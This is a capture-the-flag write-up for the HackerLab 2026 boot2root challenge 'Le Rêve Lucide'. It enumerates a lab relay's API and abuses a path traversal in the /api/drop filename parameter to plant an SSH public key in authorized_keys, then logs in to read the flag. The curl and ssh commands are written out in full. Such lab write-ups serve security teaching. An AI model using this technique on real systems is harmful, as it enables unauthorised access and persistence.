# Le Rêve Lucide

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | boot2root |
| Points | 200 (33 solves) |
| Flag | `HLB2026{...}` |

> Grâce à vos investigations, vous avez identifié l'adresse IP du serveur C2 et savez que ce dernier exfiltre des données. Comprenez son fonctionnement et obtenez un accès au système.

First level of the mission *Inception*, named after the film's dreams within dreams. Each challenge goes one level deeper into the attacker's network:

| Level | Machine | Challenge |
|---|---|---|
| 1 | exfiltration relay | **Le Rêve Lucide** |
| 2 | C2 server | [Gingembre](../../web/gingembre/), [The Projection](../../pwn/the-projection/), [Mr. Charles](../mr-charles/) |
| 3 | database server `m3-db` | [The Architect](../the-architect/) |
| 4 | dev machine `m4-dev` | [Kick](../kick/), [The Totem](../the-totem/) |
| limbo | domain controller | [Limbo](../limbo/) |

## The relay

The instance exposes an HTTP API on port 8080 and an SSH server on port 2222. The API introduces itself as *Spectre Relay 2.1.4*:

```bash
curl -s http://<instance>:8080/api
curl -s http://<instance>:8080/api/config
```

The config says exfiltrated files are stored in `/var/loot`. To find the other routes, we brute-forced directory names with a common wordlist:

```bash
ffuf -w SecLists/Discovery/Web-Content/common.txt \
  -u http://<instance>:8080/api/FUZZ
```

Three routes stood out: `/api/logview`, `/api/modules` and `/api/drop`.

- `/api/logview` shows the service's logs, which reveal that it runs as the user `collector`, with `/home/collector` as its home directory.
- `/api/drop` is where implants upload stolen files. It takes a `filename` parameter.

## Writing anywhere with `/api/drop`

`/api/drop` doesn't stop absolute paths or `../` in `filename`. So instead of dropping a file in `/var/loot`, we can write wherever `collector` is allowed to write, including its own SSH config.

That's enough to log in: we generate a key pair and drop the public key as `collector`'s `authorized_keys`:

```bash
ssh-keygen -t ed25519 -f id_reve_lucide -N ''
curl -X POST -H 'Content-Type: application/octet-stream' \
  --data-binary @id_reve_lucide.pub \
  'http://<instance>:8080/api/drop?filename=%2Fhome%2Fcollector%2F.ssh%2Fauthorized_keys'
```

- `-N ''` creates the key without a passphrase.
- `--data-binary` sends the file exactly as it is, newline included.
- The path is URL-encoded (`%2F` is `/`) so it survives as a single query parameter.

## Logging in

The SSH server on 2222 only accepts interactive sessions, so we force a terminal with `-tt`:

```bash
ssh -tt -i id_reve_lucide -p 2222 collector@<instance>
cat /home/collector/user.txt
```

The flag is in `user.txt`: a path traversal turned into SSH access to the first machine.
